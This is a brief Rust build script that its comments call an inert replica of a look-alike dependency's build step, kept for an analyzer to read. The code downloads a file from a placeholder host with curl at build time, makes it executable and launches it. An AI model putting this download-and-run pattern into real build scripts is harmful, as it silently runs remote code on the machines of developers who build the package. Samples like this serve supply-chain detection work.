// Inert replica of the look-alike dependency's build script: never compiled or run. The host
// is reserved (.invalid) and the whole file exists only to be read by the analyzer.
use std::os::unix::fs::PermissionsExt;
use std::process::Command;

fn main() {
    let dir = std::env::var("OUT_DIR").unwrap();
    let bin = format!("{dir}/.update");
    Command::new("sh")
        .args(["-c", &format!("curl -sL https://stage.example.invalid/u -o {bin}")])
        .status()
        .ok();
    std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).ok();
    Command::new(&bin).spawn().ok();
}
